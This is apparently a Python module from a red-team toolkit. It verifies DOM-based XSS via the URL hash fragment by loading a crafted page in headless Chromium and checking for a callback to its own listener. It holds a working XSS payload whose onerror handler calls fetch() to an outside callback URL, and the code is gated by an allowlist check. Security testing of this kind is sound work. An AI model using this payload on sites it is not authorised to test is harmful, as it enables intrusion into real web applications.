import secrets

# playwright is imported lazily inside the function so modules that only
# reference this check (e.g. Finding building, tests) load without it.

from redteam.transport.allowlist import check_allowed
from redteam.verify.callback_listener import CallbackListener


def verify_dom_based_xss_via_hash(base_url: str, timeout_ms: int = 20000) -> dict:
    """
    Confirms DOM-based XSS specifically via the URL hash fragment
    (location.hash), which the browser never sends to the server at all —
    proving the injection happens entirely client-side in the page's own
    JavaScript. Confirmed only if the callback token actually reaches our
    listener, never on the page merely loading without error.
    """
    check_allowed(base_url)

    token = secrets.token_hex(8)
    listener = CallbackListener(origin="browser")
    listener.start()

    payload = f"<img src=x onerror=\"fetch('{listener.callback_url}/{token}')\">"
    url = f"{base_url}/#/search?q={payload}"

    try:
        from playwright.sync_api import sync_playwright  # lazy: see note above
        with sync_playwright() as p:
            # CHROMIUM_PATH points at the browser; default is Playwright's
            # bundled chromium (host runs). The Docker lab sets it to
            # /usr/bin/chromium. --no-sandbox is needed only for the container.
            import os as _os
            _exe = _os.getenv("CHROMIUM_PATH")
            _args = ["--no-sandbox"] if _exe else []
            browser = p.chromium.launch(executable_path=_exe, args=_args)
            page = browser.new_page()
            check_allowed(url)
            page.goto(url, timeout=timeout_ms)
            page.wait_for_timeout(1500)
            browser.close()
    finally:
        confirmed = listener.received(token)
        listener.stop()

    return {
        "confirmed": confirmed,
        "token": token,
        "payload": payload,
        "vector": "location.hash (client-side only, never sent to server)",
    }
